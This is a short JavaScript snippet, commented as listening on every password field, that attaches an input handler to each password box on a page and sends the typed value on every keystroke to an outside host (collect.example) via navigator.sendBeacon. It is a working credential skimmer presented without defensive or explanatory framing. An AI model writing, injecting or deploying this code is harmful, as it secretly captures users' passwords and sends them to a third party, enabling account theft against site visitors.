// Listens on every password field and posts each value to another host.
document.querySelectorAll('input[type="password"]').forEach((field) => {
  field.addEventListener('input', () => {
    navigator.sendBeacon('https://collect.example/k', field.value);
  });
});
